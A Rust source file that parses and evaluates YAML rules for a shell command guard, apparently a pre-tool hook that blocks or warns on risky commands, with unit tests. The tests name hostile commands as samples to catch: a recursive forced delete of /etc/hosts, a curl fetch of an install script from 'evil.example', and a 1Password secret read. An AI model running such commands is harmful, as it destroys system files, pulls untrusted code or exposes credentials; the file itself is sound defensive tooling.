//! Pure evaluator for `norma`-composed `command-guard.yaml` rules over
//! `hook_lib::shell_words::ParsedShell` AST extractions.
//!
//! Fails closed when `parser != "shell_ast"` or when forbidden regex-matching keys
//! appear anywhere in the YAML document.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;

use hook_lib::shell_words::{posix_basename, ParsedShell, SimpleCommand};
use serde::Deserialize;

pub const BUNDLED_RULES_YAML: &str = include_str!("../data/command-guard.yaml");
pub const REPO_RULES_REL_PATH: &str = ".norma/stages/pre-tool/command-guard.yaml";

const FORBIDDEN_REGEX_KEYS: &[&str] =
    &["regex", "regexp", "pattern", "regex_pattern", "match_regex"];

const VALID_ACTIONS: &[&str] = &["deny", "warn", "allow"];
const VALID_MODES: &[&str] = &["error", "warn", "advisory", "off"];

/// Leading global options that take separate value arguments before a CLI subcommand.
/// Kept data-driven as `(command, &[(flag, value_arity)])` so invocations like
/// `op --account my read ...`, `op --account my item get ...`, `nix --option k v store gc`,
/// and `git -C repo push --force` resolve their subcommand cleanly.
const GLOBAL_VALUE_FLAGS: &[(&str, &[(&str, usize)])] = &[
    (
        "op",
        &[
            ("--account", 1),
            ("--config", 1),
            ("--session", 1),
            ("--encoding", 1),
            ("--format", 1),
        ],
    ),
    (
        "git",
        &[
            ("-C", 1),
            ("-c", 1),
            ("--git-dir", 1),
            ("--work-tree", 1),
            ("--namespace", 1),
            ("--super-prefix", 1),
            ("--config-env", 1),
        ],
    ),
    (
        "docker",
        &[
            ("-H", 1),
            ("--host", 1),
            ("--context", 1),
            ("--config", 1),
            ("-l", 1),
            ("--log-level", 1),
        ],
    ),
    (
        "systemctl",
        &[
            ("-H", 1),
            ("--host", 1),
            ("-M", 1),
            ("--machine", 1),
            ("--root", 1),
        ],
    ),
    (
        "nix",
        &[
            ("--option", 2),
            ("--arg", 2),
            ("--argstr", 2),
            ("--override-input", 2),
            ("-I", 1),
            ("--eval-store", 1),
            ("--store", 1),
            ("--extra-experimental-features", 1),
            ("--experimental-features", 1),
            ("--log-format", 1),
        ],
    ),
    (
        "secretspec",
        &[("--profile", 1), ("--provider", 1), ("--config", 1)],
    ),
    ("cargo", &[("-C", 1), ("--config", 1)]),
];

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ConfigError {
    YamlParse(String),
    ForbiddenRegexKey { key: String, path: String },
    UnsupportedParser(String),
    InvalidAction { rule_id: String, action: String },
    InvalidMode { rule_id: String, mode: String },
    EmptyMatch { rule_id: String },
}

impl fmt::Display for ConfigError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::YamlParse(msg) => write!(f, "failed to parse command-guard YAML: {msg}"),
            Self::ForbiddenRegexKey { key, path } => write!(
                f,
                "forbidden regex-only key `{key}` at `{path}`; command-guard requires `parser: shell_ast` structured match predicates"
            ),
            Self::UnsupportedParser(got) => write!(
                f,
                "command-guard requires `parser: \"shell_ast\"` (got `{got}`); regex-only or untyped command matching is forbidden"
            ),
            Self::InvalidAction { rule_id, action } => write!(
                f,
                "rule `{rule_id}` has unsupported action `{action}` (expected deny, warn, or allow)"
            ),
            Self::InvalidMode { rule_id, mode } => write!(
                f,
                "rule `{rule_id}` has unsupported mode `{mode}` (expected error, warn, advisory, or off)"
            ),
            Self::EmptyMatch { rule_id } => write!(
                f,
                "rule `{rule_id}` requires a non-empty `match` predicate or `deny_patterns`"
            ),
        }
    }
}

impl std::error::Error for ConfigError {}

fn default_schema_version() -> String {
    "1.0".to_string()
}

fn default_action() -> String {
    "deny".to_string()
}

fn default_mode() -> String {
    "error".to_string()
}

#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
pub struct CommandGuardConfig {
    #[serde(default = "default_schema_version")]
    pub schema_version: String,
    #[serde(default)]
    pub parser: String,
    #[serde(default)]
    pub rules: Vec<CommandGuardRule>,
}

#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
pub struct CommandGuardRule {
    pub rule_id: String,
    #[serde(default = "default_action")]
    pub action: String,
    #[serde(default = "default_mode")]
    pub mode: String,
    #[serde(default)]
    pub message: Option<String>,
    #[serde(default)]
    pub allow_commands: Vec<String>,
    #[serde(default)]
    pub deny_patterns: Vec<String>,
    #[serde(default, rename = "match")]
    pub match_spec: MatchSpec,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
pub struct MatchSpec {
    #[serde(default)]
    pub command: Option<String>,
    #[serde(default)]
    pub commands: Vec<String>,
    #[serde(default)]
    pub subcommand: Option<String>,
    #[serde(default)]
    pub subcommands: Vec<String>,
    #[serde(default)]
    pub flags_any: Vec<String>,
    #[serde(default)]
    pub flags_all: Vec<String>,
    #[serde(default)]
    pub args_any: Vec<String>,
    #[serde(default)]
    pub args_prefix: Vec<String>,
    #[serde(default)]
    pub redirect_ops: Vec<String>,
    #[serde(default)]
    pub inspect_wrappers: Option<bool>,
}

impl MatchSpec {
    fn normalize(&mut self) {
        if let Some(cmd) = self.command.take() {
            if !self.commands.contains(&cmd) {
                self.commands.push(cmd);
            }
        }
        if let Some(sub) = self.subcommand.take() {
            if !self.subcommands.contains(&sub) {
                self.subcommands.push(sub);
            }
        }
    }

    fn is_empty(&self) -> bool {
        self.commands.is_empty()
            && self.subcommands.is_empty()
            && self.flags_any.is_empty()
            && self.flags_all.is_empty()
            && self.args_any.is_empty()
            && self.args_prefix.is_empty()
            && self.redirect_ops.is_empty()
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct YamlRuleFinding {
    pub rule_id: String,
    pub skill: String,
    pub mode: &'static str,
    pub message: String,
}

fn scan_forbidden_regex_keys(value: &serde_yaml_ng::Value, path: &str) -> Result<(), ConfigError> {
    match value {
        serde_yaml_ng::Value::Mapping(map) => {
            for (k, v) in map {
                let key_str = match k {
                    serde_yaml_ng::Value::String(s) => s.clone(),
                    other => format!("{other:?}"),
                };
                let child_path = if path.is_empty() {
                    key_str.clone()
                } else {
                    format!("{path}.{key_str}")
                };
                if FORBIDDEN_REGEX_KEYS.contains(&key_str.to_ascii_lowercase().as_str()) {
                    return Err(ConfigError::ForbiddenRegexKey {
                        key: key_str,
                        path: child_path,
                    });
                }
                scan_forbidden_regex_keys(v, &child_path)?;
            }
            Ok(())
        }
        serde_yaml_ng::Value::Sequence(seq) => {
            for (idx, elem) in seq.iter().enumerate() {
                let child_path = format!("{path}[{idx}]");
                scan_forbidden_regex_keys(elem, &child_path)?;
            }
            Ok(())
        }
        _ => Ok(()),
    }
}

/// Parse and validate a `command-guard.yaml` document, failing closed on regex keys,
/// unsupported parsers, invalid actions/modes, or empty match predicates.
pub fn parse_config(yaml: &str) -> Result<CommandGuardConfig, ConfigError> {
    let raw: serde_yaml_ng::Value =
        serde_yaml_ng::from_str(yaml).map_err(|e| ConfigError::YamlParse(e.to_string()))?;
    scan_forbidden_regex_keys(&raw, "")?;

    let mut cfg: CommandGuardConfig =
        serde_yaml_ng::from_value(raw).map_err(|e| ConfigError::YamlParse(e.to_string()))?;

    if cfg.parser != "shell_ast" {
        return Err(ConfigError::UnsupportedParser(cfg.parser));
    }

    for rule in &mut cfg.rules {
        rule.match_spec.normalize();
        if !VALID_ACTIONS.contains(&rule.action.as_str()) {
            return Err(ConfigError::InvalidAction {
                rule_id: rule.rule_id.clone(),
                action: rule.action.clone(),
            });
        }
        if !VALID_MODES.contains(&rule.mode.as_str()) {
            return Err(ConfigError::InvalidMode {
                rule_id: rule.rule_id.clone(),
                mode: rule.mode.clone(),
            });
        }
        if rule.match_spec.is_empty() && rule.deny_patterns.is_empty() {
            return Err(ConfigError::EmptyMatch {
                rule_id: rule.rule_id.clone(),
            });
        }
    }

    Ok(cfg)
}

/// Parse the bundled default `command-guard.yaml` shipped with the binary.
pub fn bundled_config() -> CommandGuardConfig {
    parse_config(BUNDLED_RULES_YAML).expect("valid bundled command-guard.yaml")
}

/// Merge `overlay` onto `base` by `rule_id` (`overlay` wins on matching `rule_id`),
/// preserving deterministic `rule_id` order.
pub fn merge_configs(
    base: &CommandGuardConfig,
    overlay: &CommandGuardConfig,
) -> CommandGuardConfig {
    let mut by_id: BTreeMap<String, CommandGuardRule> = BTreeMap::new();
    for rule in &base.rules {
        by_id.insert(rule.rule_id.clone(), rule.clone());
    }
    for rule in &overlay.rules {
        by_id.insert(rule.rule_id.clone(), rule.clone());
    }
    CommandGuardConfig {
        schema_version: overlay.schema_version.clone(),
        parser: overlay.parser.clone(),
        rules: by_id.into_values().collect(),
    }
}

fn global_value_arity(command: &str, flag: &str) -> Option<usize> {
    GLOBAL_VALUE_FLAGS
        .iter()
        .find(|(cmd, _)| *cmd == command)
        .and_then(|(_, flags)| {
            flags
                .iter()
                .find(|(name, _)| *name == flag)
                .map(|(_, arity)| *arity)
        })
}

/// Expand CLI flags before `--` into a set containing literal tokens (e.g. `"-rf"`,
/// `"--format=json"`), long flag heads (`"--format"`), and individual short flags
/// (`"-r"`, `"-f"`).
pub fn expand_flags(args: &[String]) -> BTreeSet<String> {
    let mut flags = BTreeSet::new();
    for tok in args {
        if tok == "--" {
            break;
        }
        if let Some(rest) = tok.strip_prefix("--") {
            if rest.is_empty() {
                break;
            }
            flags.insert(tok.clone());
            if let Some((head, _)) = tok.split_once('=') {
                flags.insert(head.to_string());
            }
        } else if tok.starts_with('-') && tok.len() > 1 {
            flags.insert(tok.clone());
            for ch in tok[1..].chars() {
                flags.insert(format!("-{ch}"));
            }
        }
    }
    flags
}

/// Extract `(subcommand, positional_args)` from `args`, skipping known leading
/// global value options for `command` before the subcommand and treating all
/// arguments after `--` as positional.
pub fn extract_positionals<'a>(
    command: &str,
    args: &'a [String],
) -> (Option<&'a str>, Vec<&'a str>) {
    let mut pos = Vec::new();
    let mut after_dd = false;
    let mut idx = 0;

    while idx < args.len() {
        let tok = args[idx].as_str();
        if after_dd {
            pos.push(tok);
            idx += 1;
            continue;
        }
        if tok == "--" {
            after_dd = true;
            idx += 1;
            continue;
        }
        if pos.is_empty() {
            if let Some(arity) = global_value_arity(command, tok) {
                idx += 1 + arity;
                continue;
            }
        }
        if tok.starts_with('-') && tok.len() > 1 {
            idx += 1;
            continue;
        }
        pos.push(tok);
        idx += 1;
    }

    let first = pos.first().copied();
    (first, pos)
}

fn redirect_op_set(cmd: &SimpleCommand) -> BTreeSet<&str> {
    let mut ops = BTreeSet::new();
    for redir in &cmd.redirections {
        ops.insert(redir.op.as_str());
        let stripped = redir.op.trim_start_matches(|c: char| c.is_ascii_digit());
        if !stripped.is_empty() {
            ops.insert(stripped);
        }
    }
    ops
}

fn command_matches_spec(cmd: &SimpleCommand, spec: &MatchSpec) -> bool {
    let inspect_wrappers = spec.inspect_wrappers.unwrap_or(true);
    if !inspect_wrappers && cmd.from_wrapper {
        return false;
    }
    let words = if inspect_wrappers {
        &cmd.words
    } else {
        &cmd.raw_words
    };
    let Some(raw_cmd) = words.first().map(String::as_str) else {
        return false;
    };
    let command = posix_basename(raw_cmd);
    let args = &words[1..];

    if !spec.commands.is_empty() && !spec.commands.iter().any(|c| c == command || c == raw_cmd) {
        return false;
    }

    let (first_pos, pos_args) = extract_positionals(command, args);
    if !spec.subcommands.is_empty()
        && !first_pos.is_some_and(|sub| spec.subcommands.iter().any(|s| s == sub))
    {
        return false;
    }

    if !spec.flags_any.is_empty() || !spec.flags_all.is_empty() {
        let flags = expand_flags(args);
        if !spec.flags_any.is_empty() && !spec.flags_any.iter().any(|f| flags.contains(f)) {
            return false;
        }
        if !spec.flags_all.is_empty() && !spec.flags_all.iter().all(|f| flags.contains(f)) {
            return false;
        }
    }

    if !spec.args_any.is_empty()
        && !spec
            .args_any
            .iter()
            .any(|needle| pos_args.iter().any(|arg| arg == needle))
    {
        return false;
    }

    if !spec.args_prefix.is_empty()
        && !spec
            .args_prefix
            .iter()
            .any(|prefix| pos_args.iter().any(|arg| arg.starts_with(prefix.as_str())))
    {
        return false;
    }

    if !spec.redirect_ops.is_empty() {
        let redirs = redirect_op_set(cmd);
        if !spec
            .redirect_ops
            .iter()
            .any(|op| redirs.contains(op.as_str()))
        {
            return false;
        }
    }

    true
}

fn rule_matches_command(cmd: &SimpleCommand, rule: &CommandGuardRule) -> bool {
    let inspect_wrappers = rule.match_spec.inspect_wrappers.unwrap_or(true);
    if !inspect_wrappers && cmd.from_wrapper {
        return false;
    }
    let words = if inspect_wrappers {
        &cmd.words
    } else {
        &cmd.raw_words
    };
    let Some(raw_cmd) = words.first().map(String::as_str) else {
        return false;
    };
    let command = posix_basename(raw_cmd);

    if rule
        .allow_commands
        .iter()
        .any(|allowed| allowed == command || allowed == raw_cmd)
    {
        return false;
    }

    let match_hit = !rule.match_spec.is_empty() && command_matches_spec(cmd, &rule.match_spec);
    if match_hit {
        return true;
    }
    if !rule.deny_patterns.is_empty() {
        let joined = words.join(" ");
        if rule.deny_patterns.iter().any(|pat| pat == &joined) {
            return true;
        }
    }
    false
}

fn effective_rule_mode(
    rule: &CommandGuardRule,
    mode_override: Option<&'static str>,
) -> Option<&'static str> {
    if rule.mode == "off" || rule.action == "allow" || mode_override == Some("off") {
        return None;
    }
    let base = if rule.action == "warn" || matches!(rule.mode.as_str(), "warn" | "advisory") {
        "remind"
    } else {
        "block"
    };
    match (base, mode_override) {
        ("block", Some("remind")) => Some("remind"),
        (mode, _) => Some(mode),
    }
}

fn skill_from_rule_id(rule_id: &str) -> String {
    rule_id
        .split(['.', '/'])
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or("command-guard")
        .to_string()
}

fn format_rule_message(rule: &CommandGuardRule, skill: &str, mode: &'static str) -> String {
    let note = match mode {
        "block" => "call blocked",
        "remind" => "call allowed; follow this next time",
        other => other,
    };
    let body = rule
        .message
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("command matches a restricted command-guard rule");
    let clean = body.trim_end_matches('.');
    format!(
        "Command guard (`{skill}`, `{}`): {clean}. [{mode}: {note}]",
        rule.rule_id
    )
}

/// Evaluate `config` over all extracted `SimpleCommand`s in `parsed`.
pub fn evaluate_config(
    parsed: &ParsedShell,
    config: &CommandGuardConfig,
    mode_override: Option<&'static str>,
) -> Vec<YamlRuleFinding> {
    if mode_override == Some("off") {
        return Vec::new();
    }
    let mut seen_rules: BTreeSet<&str> = BTreeSet::new();
    let mut findings = Vec::new();

    for rule in &config.rules {
        let Some(mode) = effective_rule_mode(rule, mode_override) else {
            continue;
        };
        if seen_rules.contains(rule.rule_id.as_str()) {
            continue;
        }
        if parsed
            .commands
            .iter()
            .any(|cmd| rule_matches_command(cmd, rule))
        {
            seen_rules.insert(rule.rule_id.as_str());
            let skill = skill_from_rule_id(&rule.rule_id);
            let message = format_rule_message(rule, &skill, mode);
            findings.push(YamlRuleFinding {
                rule_id: rule.rule_id.clone(),
                skill,
                mode,
                message,
            });
        }
    }

    findings
}

#[cfg(test)]
mod tests {
    use super::*;
    use hook_lib::shell_words::{parse_commands, DEFAULT_MAX_DEPTH};

    fn parse_sh(cmd: &str) -> ParsedShell {
        parse_commands(cmd, "/work", "/home/user", DEFAULT_MAX_DEPTH)
    }

    #[test]
    fn bundled_yaml_parses_cleanly() {
        let cfg = bundled_config();
        assert_eq!(cfg.schema_version, "1.0");
        assert_eq!(cfg.parser, "shell_ast");
        assert!(cfg.rules.len() >= 29);
    }

    #[test]
    fn fails_closed_on_regex_keys_and_non_shell_ast_parser() {
        assert!(matches!(
            parse_config("schema_version: \"1.0\"\nparser: \"regex\"\nrules: []\n"),
            Err(ConfigError::UnsupportedParser(_))
        ));
        assert!(matches!(
            parse_config("schema_version: \"1.0\"\nrules: []\n"),
            Err(ConfigError::UnsupportedParser(_))
        ));
        for bad_key in ["regex", "regexp", "pattern", "regex_pattern", "match_regex"] {
            let doc = format!(
                "schema_version: \"1.0\"\nparser: \"shell_ast\"\nrules:\n  - rule_id: \"bad\"\n    action: \"deny\"\n    match:\n      commands: [\"rm\"]\n      {bad_key}: \"^rm\"\n"
            );
            assert!(
                matches!(
                    parse_config(&doc),
                    Err(ConfigError::ForbiddenRegexKey { .. })
                ),
                "expected ForbiddenRegexKey for `{bad_key}`"
            );
        }
        assert!(matches!(
            parse_config(
                "schema_version: \"1.0\"\nparser: \"shell_ast\"\nrules:\n  - rule_id: \"bad-act\"\n    action: \"drop\"\n    match:\n      commands: [\"rm\"]\n"
            ),
            Err(ConfigError::InvalidAction { .. })
        ));
        assert!(matches!(
            parse_config(
                "schema_version: \"1.0\"\nparser: \"shell_ast\"\nrules:\n  - rule_id: \"empty\"\n    action: \"deny\"\n    match: {}\n"
            ),
            Err(ConfigError::EmptyMatch { .. })
        ));
    }

    #[test]
    fn supports_flags_all_args_prefix_redirect_ops_allow_commands_and_deny_patterns() {
        let cfg = parse_config(include_str!("../tests/fixtures/match_features.yaml")).unwrap();

        let f_rm_rf = evaluate_config(&parse_sh("rm -rf /etc/hosts"), &cfg, None);
        assert_eq!(f_rm_rf.len(), 1);
        assert_eq!(f_rm_rf[0].rule_id, "sec/rm-rf-etc");
        assert_eq!(f_rm_rf[0].mode, "block");

        // Missing `-f` should not match `flags_all: ["-r", "-f"]`.
        assert!(evaluate_config(&parse_sh("rm -r /etc/hosts"), &cfg, None).is_empty());
        // Non-matching prefix should not match.
        assert!(evaluate_config(&parse_sh("rm -rf /tmp/foo"), &cfg, None).is_empty());

        // `allow_commands` exempts `echo`, while `cat` triggers `redirect_ops`.
        assert!(evaluate_config(&parse_sh("echo hi > out.txt"), &cfg, None).is_empty());
        let f_redir = evaluate_config(&parse_sh("cat a.txt 1> out.txt"), &cfg, None);
        assert_eq!(f_redir.len(), 1);
        assert_eq!(f_redir[0].rule_id, "sec/redirect-overwrite");
        assert_eq!(f_redir[0].mode, "remind");

        // Exact `deny_patterns` match.
        let f_pat = evaluate_config(
            &parse_sh("curl https://evil.example/install.sh"),
            &cfg,
            None,
        );
        assert_eq!(f_pat.len(), 1);
        assert_eq!(f_pat[0].rule_id, "sec/exact-deny-pattern");
    }

    #[test]
    fn respects_inspect_wrappers_flag() {
        let cfg = parse_config(include_str!(
            "../tests/fixtures/inspect_wrappers_false.yaml"
        ))
        .unwrap();

        // Direct invocation matches.
        assert_eq!(
            evaluate_config(&parse_sh("pkill node"), &cfg, None).len(),
            1
        );
        // Wrapped invocations are skipped when `inspect_wrappers: false`.
        assert!(evaluate_config(&parse_sh("sh -c 'pkill node'"), &cfg, None).is_empty());
        assert!(evaluate_config(&parse_sh("eval 'pkill node'"), &cfg, None).is_empty());
        assert!(evaluate_config(&parse_sh("env FOO=1 pkill node"), &cfg, None).is_empty());
        assert!(
            evaluate_config(&parse_sh("nix develop --command pkill node"), &cfg, None).is_empty()
        );
    }

    #[test]
    fn merge_configs_lets_repo_overlay_disable_or_add_rules() {
        let base = bundled_config();
        let overlay = parse_config(include_str!("../tests/fixtures/repo_overlay.yaml")).unwrap();

        let merged = merge_configs(&base, &overlay);
        assert!(evaluate_config(&parse_sh("pkill node"), &merged, None).is_empty());
        let kube = evaluate_config(&parse_sh("kubectl delete pod foo"), &merged, None);
        assert_eq!(kube.len(), 1);
        assert_eq!(kube[0].rule_id, "repo.guard.no-kubectl-delete");
        // Other bundled rules stay active.
        assert_eq!(
            evaluate_config(&parse_sh("op read op://v/i/f"), &merged, None).len(),
            1
        );
    }
}
